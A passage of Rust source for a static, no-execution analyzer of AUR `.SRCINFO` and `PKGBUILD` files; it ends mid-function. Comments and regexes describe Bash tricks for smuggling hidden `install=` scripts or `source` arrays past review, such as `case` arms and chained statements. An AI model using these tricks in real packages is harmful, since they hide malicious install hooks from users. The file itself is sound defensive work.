//! Pure-Rust declarative `.SRCINFO` parser and static `PKGBUILD` / `.install` analyzer.
//!
//! NEVER executes Bash, `eval`, or `source` on untrusted AUR scripts.
//! Supports bounded literal depth-1 Bash brace expansion (`{a,b}`, max 16 items) and
//! separates unsupported dynamic expressions (`dynamic_notes` -> `NeedsReview`) from
//! confirmed `.SRCINFO` <-> `PKGBUILD` mismatches (`drift_notes` -> `Rejected`).

use crate::ir::{validate_pkg_name, BuildSystem, ChecksumKind, PackageIr, SourceEntry};
use anyhow::{bail, Result};
use regex::Regex;
use solar_common::sha256::sha256_bytes;
use std::collections::BTreeMap;
use std::fs::OpenOptions;
use std::io::{ErrorKind, Read};
use std::os::unix::fs::OpenOptionsExt;
use std::path::Path;

const MAX_BRACE_EXPANSION_ITEMS: usize = 16;
const MAX_EXPANDED_TOKEN_LEN: usize = 4096;

#[derive(Debug, Clone, Default)]
struct RawSrcInfo {
    pkgbase: String,
    pkgnames: Vec<String>,
    pkgver: String,
    pkgrel: String,
    epoch: Option<String>,
    pkgdesc: String,
    url: String,
    license: Vec<String>,
    arch: Vec<String>,
    depends: Vec<String>,
    makedepends: Vec<String>,
    checkdepends: Vec<String>,
    optdepends: Vec<String>,
    provides: Vec<String>,
    conflicts: Vec<String>,
    replaces: Vec<String>,
    backup: Vec<String>,
    validpgpkeys: Vec<String>,
    install_script: Option<String>,
    install_scripts: Vec<String>,
    sources_common: Vec<String>,
    sources_arch: Vec<String>,
    sums_common: BTreeMap<String, Vec<String>>,
    sums_arch: BTreeMap<String, Vec<String>>,
}

fn parse_srcinfo_raw_for_arch(text: &str, target_arch: &str) -> RawSrcInfo {
    let mut info = RawSrcInfo::default();
    let mut in_pkgbase = true;
    let suffix = format!("_{target_arch}");

    for raw_line in text.lines() {
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let Some((k, v)) = trimmed.split_once('=') else {
            continue;
        };
        let key = k.trim();
        let val = v.trim();
        if key == "pkgbase" {
            in_pkgbase = true;
            info.pkgbase = val.to_string();
            continue;
        }
        if key == "pkgname" {
            in_pkgbase = false;
            if !val.is_empty() && !info.pkgnames.iter().any(|n| n == val) {
                info.pkgnames.push(val.to_string());
            }
            continue;
        }

        match key {
            "pkgver" => {
                if info.pkgver.is_empty() || in_pkgbase {
                    info.pkgver = val.to_string();
                }
            }
            "pkgrel" => {
                if info.pkgrel.is_empty() || in_pkgbase {
                    info.pkgrel = val.to_string();
                }
            }
            "epoch" => {
                if !val.is_empty() {
                    info.epoch = Some(val.to_string());
                }
            }
            "pkgdesc" => {
                if info.pkgdesc.is_empty() {
                    info.pkgdesc = val.to_string();
                }
            }
            "url" => {
                if info.url.is_empty() {
                    info.url = val.to_string();
                }
            }
            "license" => push_unique(&mut info.license, val),
            "arch" => push_unique(&mut info.arch, val),
            "depends" => push_unique(&mut info.depends, val),
            "makedepends" => push_unique(&mut info.makedepends, val),
            "checkdepends" => push_unique(&mut info.checkdepends, val),
            "optdepends" => push_unique(&mut info.optdepends, val),
            "provides" => push_unique(&mut info.provides, val),
            "conflicts" => push_unique(&mut info.conflicts, val),
            "replaces" => push_unique(&mut info.replaces, val),
            "backup" => push_unique(&mut info.backup, val),
            "validpgpkeys" => push_unique(&mut info.validpgpkeys, val),
            "install" => {
                if !val.is_empty() {
                    if info.install_script.is_none() {
                        info.install_script = Some(val.to_string());
                    }
                    push_unique(&mut info.install_scripts, val);
                }
            }
            "source" => info.sources_common.push(val.to_string()),
            "sha256sums" | "sha512sums" | "b2sums" | "sha1sums" | "md5sums" => {
                info.sums_common
                    .entry(key.to_string())
                    .or_default()
                    .push(val.to_string());
            }
            other => {
                if let Some(base_key) = other.strip_suffix(&suffix) {
                    match base_key {
                        "depends" => push_unique(&mut info.depends, val),
                        "makedepends" => push_unique(&mut info.makedepends, val),
                        "checkdepends" => push_unique(&mut info.checkdepends, val),
                        "optdepends" => push_unique(&mut info.optdepends, val),
                        "provides" => push_unique(&mut info.provides, val),
                        "conflicts" => push_unique(&mut info.conflicts, val),
                        "replaces" => push_unique(&mut info.replaces, val),
                        "source" => info.sources_arch.push(val.to_string()),
                        "sha256sums" | "sha512sums" | "b2sums" | "sha1sums" | "md5sums" => {
                            info.sums_arch
                                .entry(base_key.to_string())
                                .or_default()
                                .push(val.to_string());
                        }
                        _ => {}
                    }
                }
            }
        }
    }

    info
}

fn push_unique(vec: &mut Vec<String>, val: &str) {
    if !val.is_empty() && !vec.iter().any(|x| x == val) {
        vec.push(val.to_string());
    }
}

fn split_source_uri(raw: &str) -> (Option<String>, String) {
    if let Some((fname, uri)) = raw.split_once("::") {
        let f = fname.trim();
        let u = uri.trim();
        if !f.is_empty() && !u.is_empty() {
            return (Some(f.to_string()), u.to_string());
        }
    }
    (None, raw.trim().to_string())
}

fn resolve_checksum_for_idx(
    sums: &BTreeMap<String, Vec<String>>,
    idx: usize,
) -> (ChecksumKind, String) {
    let order = [
        ("sha512sums", ChecksumKind::Sha512),
        ("b2sums", ChecksumKind::Blake2b),
        ("sha256sums", ChecksumKind::Sha256),
        ("sha1sums", ChecksumKind::Sha1),
        ("md5sums", ChecksumKind::Md5),
    ];
    for (key, kind) in order {
        if let Some(list) = sums.get(key) {
            if let Some(val) = list.get(idx) {
                let clean = val.trim();
                if clean.eq_ignore_ascii_case("SKIP") {
                    return (ChecksumKind::Skip, "SKIP".to_string());
                }
                if !clean.is_empty() {
                    return (kind, clean.to_ascii_lowercase());
                }
            }
        }
    }
    (ChecksumKind::Missing, String::new())
}

/// Static scalar + array extractor for `PKGBUILD` (zero Bash execution).
#[derive(Debug, Clone, Default)]
pub struct StaticPkgbuildView {
    pub scalars: BTreeMap<String, String>,
    pub arrays: BTreeMap<String, Vec<String>>,
    /// `install=...` declarations inside `package()` / `package_<split>()` functions.
    pub package_fn_installs: Vec<String>,
    pub has_prepare_fn: bool,
    pub has_build_fn: bool,
    pub has_check_fn: bool,
    pub has_package_fn: bool,
}

fn unquote_bash_token(tok: &str) -> String {
    let t = tok.trim();
    if t.len() >= 2 && ((t.starts_with('\'') && t.ends_with('\'')) || (t.starts_with('"') && t.ends_with('"'))) {
        return t[1..t.len() - 1].to_string();
    }
    t.to_string()
}

fn tokenize_bash_array_body(body: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    // Quote state: None, Some('\''), Some('"'), or Some('A') for ANSI-C `$'...'`
    let mut quote: Option<char> = None;
    let mut chars = body.chars().peekable();

    while let Some(c) = chars.next() {
        if let Some(q) = quote {
            if c == '\\' && (q == '"' || q == 'A') {
                if let Some(next_c) = chars.next() {
                    cur.push(next_c);
                }
            } else if (q == 'A' && c == '\'') || c == q {
                quote = None;
            } else {
                cur.push(c);
            }
        } else {
            if c == '$' && chars.peek() == Some(&'\'') {
                chars.next();
                quote = Some('A');
                continue;
            }
            match c {
                // In Bash, `#` only starts a comment at word start (`cur.is_empty()`), NEVER mid-word (`a#b`).
                '#' if cur.is_empty() => {
                    for nc in chars.by_ref() {
                        if nc == '\n' {
                            break;
                        }
                    }
                }
                '\'' | '"' => {
                    quote = Some(c);
                }
                '\\' => {
                    if let Some(next_c) = chars.next() {
                        if next_c != '\n' {
                            cur.push(next_c);
                        }
                    }
                }
                w if w.is_whitespace() => {
                    if !cur.is_empty() {
                        out.push(std::mem::take(&mut cur));
                    }
                }
                _ => cur.push(c),
            }
        }
    }
    if !cur.is_empty() {
        out.push(cur);
    }
    out
}

/// Persistent Bash quote & nested-parenthesis lexer state shared across lines in `parse_pkgbuild_static`.
#[derive(Debug, Clone, Default)]
struct BashLineLexerState {
    /// None, Some(b'\''), Some(b'"'), or Some(b'A') for ANSI-C `$'...'`
    quote: Option<u8>,
    /// Stack of outer quote states for nested `$(...)` and plain `(` subshells/groups.
    paren_stack: Vec<Option<u8>>,
}

/// Scans one line (updating persistent `BashLineLexerState` and `brace_depth`) and extracts every
/// Bash `install=<word>` assignment when `capture_installs` is true.
///
/// Tracks `$'...'` ANSI-C escapes, nested `(` inside `"$( ... )"` / `$(( ... ))`, mid-word `#`,
/// and `{#` so neither single-line nor multi-line quoting tricks can desync `brace_depth` or hide `install=`.
fn scan_bash_line_stateful(
    slice: &str,
    state: &mut BashLineLexerState,
    brace_depth: &mut i32,
    capture_installs: bool,
    out_installs: &mut Vec<String>,
) {
    let bytes = slice.as_bytes();
    let len = bytes.len();
    let mut idx = 0usize;
    let mut at_assign_boundary = true;
    let mut at_comment_boundary = true;

    while idx < len {
        let b = bytes[idx];
        if let Some(q) = state.quote {
            at_assign_boundary = false;
            at_comment_boundary = false;
            if b == b'\\' && (q == b'"' || q == b'A') && idx + 1 < len {
                let next_ch = slice[idx + 1..].chars().next().unwrap();
                idx += 1 + next_ch.len_utf8();
                continue;
            }
            if q == b'"' && b == b'$' && idx + 1 < len && bytes[idx + 1] == b'(' {
                state.paren_stack.push(Some(b'"'));
                state.quote = None;
                at_assign_boundary = true;
                at_comment_boundary = true;
                idx += 2;
                continue;
            }
            let close_byte = if q == b'A' { b'\'' } else { q };
            if b == close_byte {
                state.quote = None;
            }
            let ch = slice[idx..].chars().next().unwrap();
            idx += ch.len_utf8();
            continue;
        }
        if b == b'#' && at_comment_boundary {
            break;
        }
        if capture_installs
            && at_assign_boundary
            && (slice[idx..].starts_with("install=") || slice[idx..].starts_with("install+="))
        {
            if slice[idx..].starts_with("install+=") {
                idx += "install+=".len();
                push_unique(out_installs, "$INSTALL_APPEND_UNSUPPORTED");
            } else {
                idx += "install=".len();
            }
            let mut val = String::new();
            let mut wq: Option<u8> = None;
            let mut w_parens: Vec<Option<u8>> = Vec::new();
            while idx < len {
                let c = bytes[idx];
                if let Some(q) = wq {
                    if c == b'\\' && (q == b'"' || q == b'A') && idx + 1 < len {
                        let next_ch = slice[idx + 1..].chars().next().unwrap();
                        val.push(next_ch);
                        idx += 1 + next_ch.len_utf8();
                        continue;
                    }
                    if q == b'"' && c == b'$' && idx + 1 < len && bytes[idx + 1] == b'(' {
                        w_parens.push(Some(b'"'));
                        wq = None;
                        val.push_str("$(");
                        idx += 2;
                        continue;
                    }
                    let close_byte = if q == b'A' { b'\'' } else { q };
                    if c == close_byte {
                        wq = None;
                        idx += 1;
                        continue;
                    }
                    let ch = slice[idx..].chars().next().unwrap();
                    val.push(ch);
                    idx += ch.len_utf8();
                } else if !w_parens.is_empty() {
                    if c == b'\\' && idx + 1 < len {
                        let next_ch = slice[idx + 1..].chars().next().unwrap();
                        val.push('\\');
                        val.push(next_ch);
                        idx += 1 + next_ch.len_utf8();
                        continue;
                    }
                    if c == b'$' && idx + 1 < len && bytes[idx + 1] == b'\'' {
                        wq = Some(b'A');
                        val.push_str("$'");
                        idx += 2;
                        continue;
                    }
                    if c == b'$' && idx + 1 < len && bytes[idx + 1] == b'(' {
                        w_parens.push(None);
                        val.push_str("$(");
                        idx += 2;
                        continue;
                    }
                    if c == b'(' {
                        w_parens.push(None);
                        val.push('(');
                        idx += 1;
                        continue;
                    }
                    if c == b')' {
                        wq = w_parens.pop().unwrap_or(None);
                        val.push(')');
                        idx += 1;
                        continue;
                    }
                    if c == b'\'' || c == b'"' {
                        wq = Some(c);
                        val.push(c as char);
                        idx += 1;
                        continue;
                    }
                    let ch = slice[idx..].chars().next().unwrap();
                    val.push(ch);
                    idx += ch.len_utf8();
                } else {
                    if c == b'$' && idx + 1 < len && bytes[idx + 1] == b'(' {
                        w_parens.push(None);
                        val.push_str("$(");
                        idx += 2;
                        continue;
                    }
                    if c == b'$' && idx + 1 < len && bytes[idx + 1] == b'\'' {
                        wq = Some(b'A');
                        idx += 2;
                        continue;
                    }
                    match c {
                        b'\'' | b'"' => {
                            wq = Some(c);
                            idx += 1;
                        }
                        b'\\' if idx + 1 < len => {
                            let next_ch = slice[idx + 1..].chars().next().unwrap();
                            val.push(next_ch);
                            idx += 1 + next_ch.len_utf8();
                        }
                        // Mid-word `#` is a literal character in Bash, never a comment!
                        b' ' | b'\t' | b'\r' | b'\n' | b';' | b'&' | b'|' | b'}' | b')' => {
                            break;
                        }
                        _ => {
                            let ch = slice[idx..].chars().next().unwrap();
                            val.push(ch);
                            idx += ch.len_utf8();
                        }
                    }
                }
            }
            // Persist any unclosed quote or subshell at EOL back into `state` AND fail closed
            // by emitting a dynamic marker so multi-line `install="\n}\n"` NEVER drops state or hides drift.
            if wq.is_some() || !w_parens.is_empty() {
                state.quote = wq;
                state.paren_stack.extend(w_parens);
                push_unique(out_installs, "$UNCLOSED_MULTILINE_INSTALL");
            } else if !val.is_empty() {
                push_unique(out_installs, &val);
            }
            at_assign_boundary = false;
            at_comment_boundary = false;
            continue;
        }
        if b == b'$' && idx + 1 < len && bytes[idx + 1] == b'\'' {
            state.quote = Some(b'A');
            at_assign_boundary = false;
            at_comment_boundary = false;
            idx += 2;
            continue;
        }
        if b == b'$' && idx + 1 < len && bytes[idx + 1] == b'(' {
            state.paren_stack.push(None);
            at_assign_boundary = true;
            at_comment_boundary = true;
            idx += 2;
            continue;
        }
        if b == b'(' {
            // Track plain unquoted `(` as well so nested `(echo 1)` inside `"$( (echo 1); ... )"`
            // never prematurely pops the outer double-quote context.
            state.paren_stack.push(None);
            at_assign_boundary = true;
            at_comment_boundary = true;
            idx += 1;
            continue;
        }
        if b == b')' {
            if !state.paren_stack.is_empty() {
                state.quote = state.paren_stack.pop().unwrap_or(None);
                at_assign_boundary = false;
                at_comment_boundary = false;
            } else {
                // Unstacked `)` (e.g. `case $x in a)install=evil.install;; esac`) starts a new command!
                at_assign_boundary = true;
                at_comment_boundary = true;
            }
            idx += 1;
            continue;
        }
        match b {
            b'\'' | b'"' => {
                state.quote = Some(b);
                at_assign_boundary = false;
                at_comment_boundary = false;
                idx += 1;
            }
            b'\\' if idx + 1 < len => {
                let next_ch = slice[idx + 1..].chars().next().unwrap();
                idx += 1 + next_ch.len_utf8();
                at_assign_boundary = false;
                at_comment_boundary = false;
            }
            b'{' => {
                if state.paren_stack.is_empty() {
                    *brace_depth += 1;
                }
                // `{` allows a following assignment (`{ install=...`), but `{#` is a literal word, NOT a comment.
                at_assign_boundary = true;
                at_comment_boundary = false;
                idx += 1;
            }
            b'}' => {
                if state.paren_stack.is_empty() {
                    *brace_depth = (*brace_depth - 1).max(0);
                }
                at_assign_boundary = false;
                at_comment_boundary = false;
                idx += 1;
            }
            b' ' | b'\t' | b'\r' | b'\n' | b';' | b'&' | b'|' => {
                at_assign_boundary = true;
                at_comment_boundary = true;
                idx += 1;
            }
            _ => {
                let ch = slice[idx..].chars().next().unwrap();
                idx += ch.len_utf8();
                at_assign_boundary = false;
                at_comment_boundary = false;
            }
        }
    }
}

pub fn parse_pkgbuild_static(text: &str) -> StaticPkgbuildView {
    let mut view = StaticPkgbuildView::default();
    let fn_re = Regex::new(
        r"(?m)^\s*(?:function\s+(prepare|build|check|package(?:_[A-Za-z0-9@._+-]+)?)(?:\s*\(\s*\))?|(prepare|build|check|package(?:_[A-Za-z0-9@._+-]+)?)\s*\(\s*\))\s*\{?",
    )
    .unwrap();
    for cap in fn_re.captures_iter(text) {
        let name = cap
            .get(1)
            .or_else(|| cap.get(2))
            .map(|m| m.as_str())
            .unwrap_or("");
        if name == "prepare" {
            view.has_prepare_fn = true;
        } else if name == "build" {
            view.has_build_fn = true;
        } else if name == "check" {
            view.has_check_fn = true;
        } else if name.starts_with("package") {
            view.has_package_fn = true;
        }
    }

    let lines: Vec<&str> = text.lines().collect();
    let mut i = 0usize;
    let mut brace_depth: i32 = 0;
    let mut lex_state = BashLineLexerState::default();

    while i < lines.len() {
        let line = lines[i];
        let trimmed = line.trim();
        if lex_state.quote.is_none() && (trimmed.is_empty() || trimmed.starts_with('#')) {
            i += 1;
            continue;
        }
        if brace_depth == 0 && lex_state.quote.is_none() && lex_state.paren_stack.is_empty() {
            if let Some((lhs_raw, rhs_raw)) = trimmed.split_once('=') {
                let is_append = lhs_raw.ends_with('+');
                let key = lhs_raw.trim_end_matches('+').trim();
                let is_ident = !key.is_empty()
                    && key
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || b == b'_');
                if is_ident {
                    let rhs = rhs_raw.trim_start();
                    if let Some(after_paren) = rhs.strip_prefix('(') {
                        let mut body = String::new();
                        let mut found_close = false;
                        let mut trailing_after_close = String::new();
                        let mut arr_lex = BashLineLexerState::default();
                        if let Some((inside, rest)) =
                            find_unquoted_close_paren_stateful(after_paren, &mut arr_lex)
                        {
                            body.push_str(inside);
                            trailing_after_close.push_str(rest);
                            found_close = true;
                        } else {
                            body.push_str(after_paren);
                            body.push('\n');
                            while i + 1 < lines.len() {
                                i += 1;
                                let next_l = lines[i];
                                if let Some((inside, rest)) =
                                    find_unquoted_close_paren_stateful(next_l, &mut arr_lex)
                                {
                                    body.push_str(inside);
                                    trailing_after_close.push_str(rest);
                                    found_close = true;
                                    break;
                                }
                                body.push_str(next_l);
                                body.push('\n');
                            }
                        }
                        if found_close {
                            let items = tokenize_bash_array_body(&body);
                            let prev_scalar = view.scalars.remove(key);
                            let entry = view.arrays.entry(key.to_string()).or_default();
                            if !is_append {
                                entry.clear();
                            } else if entry.is_empty() {
                                // Match Bash semantics: `_x=a; _x+=(b)` preserves `a` at index 0.
                                if let Some(prev) = prev_scalar {
                                    entry.push(prev);
                                }
                            }
                            entry.extend(items);
                            // NEVER discard statements after `)` on the same line (e.g. `_unused=(a); source=(evil); install=evil.install`)!
                            // Strip trailing comments BEFORE trimming (in Bash, `)` ends a token so `#` after `)` or spaces starts a comment).
                            let tail = strip_unquoted_comment_with_init(&trailing_after_close, true).trim();
                            if !tail.is_empty() {
                                scan_bash_line_stateful(
                                    tail,
                                    &mut lex_state,
                                    &mut brace_depth,
                                    true,
                                    &mut view.package_fn_installs,
                                );
                                // Conservatively catch chained `; source=(...)` / `; depends=(...)` / `; pkgver=...` using quote-aware `;` split
                                for stmt in split_unquoted_semicolons(tail) {
                                    let st = stmt.trim();
                                    if let Some((tlhs, trhs)) = st.split_once('=') {
                                        let tlhs_trimmed = tlhs.trim_end();
                                        let is_tail_append = tlhs_trimmed.ends_with('+');
                                        let tk = tlhs_trimmed.trim_end_matches('+').trim();
                                        if matches!(
                                            tk,
                                            "source"
                                                | "source_x86_64"
                                                | "source_aarch64"
                                                | "sha256sums"
                                                | "sha256sums_x86_64"
                                                | "sha256sums_aarch64"
                                                | "sha512sums"
                                                | "sha512sums_x86_64"
                                                | "sha512sums_aarch64"
                                                | "b2sums"
                                                | "b2sums_x86_64"
                                                | "b2sums_aarch64"
                                                | "sha1sums"
                                                | "sha1sums_x86_64"
                                                | "sha1sums_aarch64"
                                                | "md5sums"
                                                | "md5sums_x86_64"
                                                | "md5sums_aarch64"
                                                | "depends"
                                                | "depends_x86_64"
                                                | "depends_aarch64"
                                                | "makedepends"
                                                | "makedepends_x86_64"
                                                | "makedepends_aarch64"
                                                | "checkdepends"
                                                | "checkdepends_x86_64"
                                                | "checkdepends_aarch64"
                                                | "optdepends"
                                                | "optdepends_x86_64"
                                                | "optdepends_aarch64"
                                                | "provides"
                                                | "provides_x86_64"
                                                | "provides_aarch64"
                                                | "conflicts"
                                                | "conflicts_x86_64"
                                                | "conflicts_aarch64"
                                                | "replaces"
                                                | "replaces_x86_64"
                                                | "replaces_aarch64"
                                                | "pkgname"
                                                | "pkgbase"
                                                | "pkgver"
                                                | "pkgrel"
                                                | "epoch"
                                                | "install"
                                        ) {
                                            let tr = trhs.trim();
                                            if let Some(after_p) = tr.strip_prefix('(') {
                                                let mut sub_lex = BashLineLexerState::default();
                                                let sub_items = if let Some((ins, _)) =
                                                    find_unquoted_close_paren_stateful(after_p, &mut sub_lex)
                                                {
                                                    tokenize_bash_array_body(ins)
                                                } else {
                                                    vec!["$UNPARSED_TRAILING_ARRAY".to_string()]
                                                };
                                                let prev_scalar = view.scalars.remove(tk);
                                                let entry = view.arrays.entry(tk.to_string()).or_default();
                                                if !is_tail_append {
                                                    entry.clear();
                                                } else if entry.is_empty() {
                                                    if let Some(prev) = prev_scalar {
                                                        entry.push(prev);
                                                    }
                                                }
                                                entry.extend(sub_items);
                                            } else {
                                                let val = unquote_bash_token(tr);
                                                if is_tail_append {
                                                    view.scalars
                                                        .entry(tk.to_string())
                                                        .or_default()
                                                        .push_str(&val);
                                                } else {
                                                    view.scalars.insert(tk.to_string(), val);
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                            i += 1;
                            continue;
                        }
                    } else {
                        // Strip comments BEFORE trim_start so `key= #comment` strips `#comment` while `install=#evil` stays literal!
                        let cleaned = strip_unquoted_comment_with_init(rhs_raw, false);
                        let val = unquote_bash_token(cleaned.trim());
                        // Bash scalar reassignment overwrites element 0; clear stale array snapshot
                        // so `${key[0]}` can NEVER return a stale earlier value during drift checks.
                        view.arrays.remove(key);
                        view.scalars.insert(key.to_string(), val);
                    }
                }
            }
        }
        // Advance unified multi-line quote/subshell/brace lexer AND capture `install=` / `install+=`
        // across ALL lines (including top-level blocks, `;`-chains, subshell `package() (...)`, and `case` arms)
        // except simple single-assignment top-level `install=...` already stored in `view.scalars["install"]`.
        let simple_top_install = brace_depth == 0
            && lex_state.quote.is_none()
            && lex_state.paren_stack.is_empty()
            && trimmed.starts_with("install=")
            && split_unquoted_semicolons(strip_unquoted_comment_with_init(trimmed, false)).len() == 1;
        scan_bash_line_stateful(
            line,
            &mut lex_state,
            &mut brace_depth,
            !simple_top_install,
            &mut view.package_fn_installs,
        );
        i += 1;
    }

    // CONSERVATIVE FAIL-CLOSED GLOBAL `install=` / `install+=` GATE:
    // Any `install=` or `install+=` at any Bash boundary (including `case` `)`) outside pure `#` comment lines
    // MUST either fail closed on `+=` or match an EXACT already-accounted literal/token (NEVER `.starts_with()`).
    let global_install_re = Regex::new(r"(?:^|[\s;&|{()])install(\+)?=").unwrap();
    let clean_literal_re =
        Regex::new(r#"^(?:"([^"$\`\\]+)"|'([^']+)'|([A-Za-z0-9._+-]+))(?:[\s;&|})].*|$)"#).unwrap();
    for raw_line in &lines {
        let tr = raw_line.trim();
        if tr.starts_with('#') {
            continue;
        }
        for cap_m in global_install_re.captures_iter(raw_line) {
            if cap_m.get(1).is_some() {
                push_unique(&mut view.package_fn_installs, "$INSTALL_APPEND_UNSUPPORTED");
                continue;
            }
            let after_eq = &raw_line[cap_m.get(0).unwrap().end()..];
            if let Some(cap) = clean_literal_re.captures(after_eq) {
                let lit = cap
                    .get(1)
                    .or_else(|| cap.get(2))
                    .or_else(|| cap.get(3))
                    .map(|x| x.as_str())
                    .unwrap_or("");
                let accounted_top = view.scalars.get("install").is_some_and(|v| v == lit);
                let accounted_fn = view.package_fn_installs.iter().any(|v| v == lit);
                if !accounted_top && !accounted_fn && !lit.is_empty() {
                    push_unique(&mut view.package_fn_installs, lit);
                }
            } else {
                // Exact (comment-stripped) RHS token verification — NEVER `.starts_with()` or blanket `fn_has_dynamic`!
                let rhs_no_comment = strip_unquoted_comment_with_init(after_eq, false).trim();
                let unq = unquote_bash_token(rhs_no_comment);
                let accounted_exact = view
                    .scalars
                    .get("install")
                    .is_some_and(|v| !v.is_empty() && (v == rhs_no_comment || v == &unq))
                    || view
                        .package_fn_installs
                        .iter()
                        .any(|v| !v.is_empty() && (v == rhs_no_comment || v == &unq));
                if !accounted_exact {
                    push_unique(&mut view.package_fn_installs, "$UNPARSED_INSTALL_ASSIGNMENT");
                }
            }
        }
    }

    view
}

/// Multi-line stateful scanner for the closing `)` of a Bash array assignment `key=(...)`.
/// Persists quotes (`'...'`, `"..."`, `$'...'`) and nested `$(...)` across lines so quoted `)`
/// inside `_unused=('a\n)\n')` NEVER terminates the array early.
fn find_unquoted_close_paren_stateful<'a>(
    s: &'a str,
    state: &mut BashLineLexerState,
) -> Option<(&'a str, &'a str)> {
    let bytes = s.as_bytes();
    let len = bytes.len();
    let mut idx = 0usize;
    let mut at_word_start = state.quote.is_none();
    while idx < len {
        let b = bytes[idx];
        if let Some(q) = state.quote {
            at_word_start = false;
            if b == b'\\' && (q == b'"' || q == b'A') && idx + 1 < len {
                let next_ch = s[idx + 1..].chars().next().unwrap();
                idx += 1 + next_ch.len_utf8();
                continue;
            }
            if q == b'"' && b == b'$' && idx + 1 < len && bytes[idx + 1] == b'(' {
                state.paren_stack.push(Some(b'"'));
                state.quote = None;
                at_word_start = true;
                idx += 2;
                continue;
            }
            let close_byte = if q == b'A' { b'\'' } else { q };
            if b == close_byte {
                state.quote = None;
            }
            let ch = s[idx..].chars().next().unwrap();
            idx += ch.len_utf8();
            continue;
        }
        if b == b'$' && idx + 1 < len && bytes[idx + 1] == b'\'' {
            state.quote = Some(b'A');
            at_word_start = false;
            idx += 2;
            continue;
        }
        if b == b'$' && idx + 1 < len && bytes[idx + 1] == b'(' {
            state.paren_stack.push(None);
            at_word_start = true;
            idx += 2;
            continue;
        }
        if b == b'(' {
            state.paren_stack.push(None);
            at_word_start = true;
            idx += 1;
            continue;
        }
        match b {
            // In Bash, `#` only begins a comment at a word boundary, never mid-word (`a#b`).
            b'#' if at_word_start => break,
            b'\'' | b'"' => {
                state.quote = Some(b);
                at_word_start = false;
                idx += 1;
            }
            b'\\' if idx + 1 < len => {
                let next_ch = s[idx + 1..].chars().next().unwrap();
                idx += 1 + next_ch.len_utf8();
                at_word_start = false;
            }
            b')' => {
                if !state.paren_stack.is_empty() {
                    state.quote = state.paren_stack.pop().unwrap_or(None);
                    at_word_start = false;
                    idx += 1;
                } else {
                    return Some((&s[..idx], &s[idx + 1..]));
                }
            }
            b' ' | b'\t' | b'\r' | b'\n' => {
                at_word_start = true;
                idx += 1;
            }
            _ => {
                let ch = s[idx..].chars().next().unwrap();
                idx += ch.len_utf8();
                at_word_start = false;
            }
        }
    }
    None
}

/// Splits a Bash statement list on unquoted `;` only (preserving `;` inside `'...'` and `"..."`).
fn split_unquoted_semicolons(s: &str) -> Vec<&str> {
    let mut out = Vec::new();
    let mut start = 0usize;
    let mut quote: Option<char> = None;
    let mut escaped = false;
    for (idx, ch) in s.char_indices() {
        if escaped {
            escaped = false;
            continue;
        }
        if let Some(q) = quote {
            if ch == '\\' && q == '"' {
                escaped = true;
            } else if ch == q {
                quote = None;
            }
        } else {
            match ch {
                '\'' | '"' => quote = Some(ch),
                '\\' => escaped = true,
                ';' => {
                    out.push(&s[start..idx]);
                    start = idx + 1;
                }
                _ => {}
            }
        }
    }
    out.push(&s[start..]);
    out
}

/// Strips trailing Bash comments from a RHS or post-`)` tail.
/// When `after_ws_init == false` (directly after `=`), `#` only starts a comment after whitespace
/// (`install=#evil` stays literal while `key= #comment` strips `#comment`).
/// When `after_ws_init == true` (directly after `)`), `#` starts a comment immediately (`arr=(a)#note`).
fn strip_unquoted_comment_with_init(s: &str, after_ws_init: bool) -> &str {
    let mut quote: Option<char> = None;
    let mut escaped = false;
    let mut after_ws = after_ws_init;
    for (idx, ch) in s.char_indices() {
        if escaped {
            escaped = false;
            after_ws = false;
            continue;
        }
        if let Some(q) = quote {
            if ch == '\\' && q == '"' {
                escaped = true;
            } else if ch == q {
                quote = None;
            }
            after_ws = false;
        } else {
            match ch {
                '\'' | '"' => {
                    quote = Some(ch);
                    after_ws = false;
                }
                '\\' => {
                    escaped = true;
                    after_ws = false;
                }
                '#' if after_ws => return &s[..idx],
                w if w.is_whitespace() => after_ws = true,
                _ => after_ws = false,
            }
        }
    }
    s
}

/// Safe pure-Rust literal scalar expansion (ZERO `eval`, ZERO command substitution).
/// Handles `${var}`, `$var`, and simple suffix removal `${var%-suffix}` on verified literal scalars.
pub fn expand_safe_vars(input: &str, vars: &BTreeMap<String, String>) -> String {
    let mut cur = input.to_string();
    // Max 2 bounded passes so `_pkgname` referencing `pkgbase` resolves cleanly without loops
    for _pass in 0..2 {
        let mut next = cur.clone();
        // Sort keys by descending length so `$pkgver_full` is replaced before `$pkgver`
        let mut keys: Vec<&String> = vars.keys().collect();
        keys.sort_by(|a, b| b.len().cmp(&a.len()));
        for key in keys {
            let val = &vars[key];
            if val.contains('$') || val.contains('`') || val.contains('\n') || val.contains(';') {
                continue;
            }
            let is_array_index = key.contains('[');
            if !is_array_index {
                // Handle `${key%-suffix}` static literal suffix stripping ONLY (strict safe charset;
                // rejects backticks, globs `*`/`?`/`[`/`\`, longest-suffix `%%`, `$`, `{`).
                let strip_prefix = format!("${{{key}%");
                while let Some(pos) = next.find(&strip_prefix) {
                    let after = &next[pos + strip_prefix.len()..];
                    if let Some(close) = after.find('}') {
                        let suffix = &after[..close];
                        let safe_literal_suffix = !suffix.is_empty()
                            && suffix.bytes().all(|b| {
                                b.is_ascii_alphanumeric()
                                    || matches!(b, b'-' | b'_' | b'.' | b'+' | b'/')
                            });
                        if safe_literal_suffix {
                            let stripped = val.strip_suffix(suffix).unwrap_or(val);
                            let mut rebuilt = String::with_capacity(next.len());
                            rebuilt.push_str(&next[..pos]);
                            rebuilt.push_str(stripped);
                            rebuilt.push_str(&after[close + 1..]);
                            next = rebuilt;
                            continue;
                        }
                    }
                    break;
                }
            }
            next = next.replace(&format!("${{{key}}}"), val);
            if !is_array_index {
                // Boundary-safe `$key` replacement so `$pkg` doesn't corrupt `$pkgbase`
                next = replace_dollar_var_boundary(&next, key, val);
            }
            if next.len() > MAX_EXPANDED_TOKEN_LEN {
                return cur;
            }
        }
        if next == cur {
            break;
        }
        cur = next;
    }
    cur
}

fn replace_dollar_var_boundary(s: &str, key: &str, val: &str) -> String {
    let pat = format!("${key}");
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(idx) = rest.find(&pat) {
        out.push_str(&rest[..idx]);
        let after = &rest[idx + pat.len()..];
        let next_is_ident = after
            .bytes()
            .next()
            .is_some_and(|b| b.is_ascii_alphanumeric() || b == b'_');
